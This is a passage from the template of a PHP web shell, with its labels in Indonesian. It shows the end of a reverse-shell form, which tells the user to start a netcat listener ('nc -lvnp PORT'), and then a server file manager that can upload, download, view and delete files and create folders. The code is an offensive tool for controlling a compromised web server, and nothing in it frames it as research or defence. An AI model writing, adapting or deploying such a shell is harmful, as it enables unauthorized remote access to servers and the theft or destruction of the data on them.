            </select>
            <button type="submit">jalankan</button>
        </form>
        <div class="meta" style="padding:6px 2px 0">
            <span>jalankan listener dulu, mis. <code>nc -lvnp PORT</code></span>
        </div>
        <?php if ($__rsh !== null): ?>
            <?php if ($__rsh['cmd'] !== ''): ?>
            <div class="box"><span class="lbl">perintah</span><?= wcp_h($__rsh['cmd']) ?></div>
            <?php endif; ?>
            <div class="box"<?= $__rsh['ok'] ? '' : ' style="color:#ff8b8b"' ?>><span class="lbl">status</span><?= wcp_h($__rsh['out']) ?></div>
        <?php endif; ?>
    </div>

    <?php if ($__writable): ?>
    <form class="up" method="post" enctype="multipart/form-data" action="<?= wcp_h(wcp_q(['p' => $__dir])) ?>">
        <input type="hidden" name="a" value="up">
        <input type="file" name="f[]" multiple>
        <button type="submit">upload</button>
    </form>
    <form class="up" method="post" action="<?= wcp_h(wcp_q(['p' => $__dir])) ?>">
        <input type="hidden" name="a" value="mkdir">
        <input type="text" name="n" placeholder="nama folder">
        <button type="submit">buat folder</button>
    </form>
    <?php endif; ?>

    <table>
        <tr><th>nama</th><th>ukuran</th><th>diubah</th><th>perm</th><th>aksi</th></tr>
        <?php if ($__dir !== '/'): ?>
        <tr>
            <td class="n"><a class="d" href="<?= wcp_h(wcp_q(['p' => dirname($__dir)])) ?>">../</a></td>
            <td class="sz">-</td><td class="dt">-</td><td class="pm">-</td><td class="act"></td>
        </tr>
        <?php endif; ?>
        <?php if (!$__readable): ?>
        <tr><td colspan="5" class="empty">direktori tidak bisa dibaca</td></tr>
        <?php elseif ($__items === []): ?>
        <tr><td colspan="5" class="empty">kosong</td></tr>
        <?php endif; ?>
        <?php foreach ($__items as $name):
            $full = $__dir . '/' . $name;
            $isDir = is_dir($full);
            if (is_link($full)) {
                $kind = 'link';
            } elseif ($isDir) {
                $kind = 'dir';
            } else {
                $kind = 'file';
            }
        ?>
        <tr>
            <td class="n">
                <?php if ($isDir): ?>
                    <a class="d" href="<?= wcp_h(wcp_q(['p' => $full])) ?>"><?= wcp_h($name) ?>/</a>
                <?php else: ?>
                    <a href="<?= wcp_h(wcp_q(['p' => $__dir, 'a' => 'view', 'f' => $name])) ?>"><?= wcp_h($name) ?></a>
                    <?php if ($kind === 'link'): ?><span class="sz">→ <?= wcp_h((string) @readlink($full)) ?></span><?php endif; ?>
                <?php endif; ?>
            </td>
            <td class="sz"><?= $isDir ? '-' : wcp_h(wcp_size((int) @filesize($full))) ?></td>
            <td class="dt"><?= wcp_h(date('d/m/y H:i', (int) @filemtime($full))) ?></td>
            <td class="pm"><?= wcp_h(substr(sprintf('%o', (int) @fileperms($full)), -4)) ?></td>
            <td class="act">
                <?php if (!$isDir): ?><a href="<?= wcp_h(wcp_q(['p' => $__dir, 'a' => 'dl', 'f' => $name])) ?>">dl</a><?php endif; ?>
                <form method="post" action="<?= wcp_h(wcp_q(['p' => $__dir])) ?>" onsubmit="return confirm('hapus item ini?')">
                    <input type="hidden" name="a" value="del">
                    <input type="hidden" name="f" value="<?= wcp_h($name) ?>">
                    <button class="del" type="submit">hapus</button>
                </form>
            </td>
        </tr>
        <?php endforeach; ?>
    </table>
<?php endif; ?>
</div>
</body>
</html>
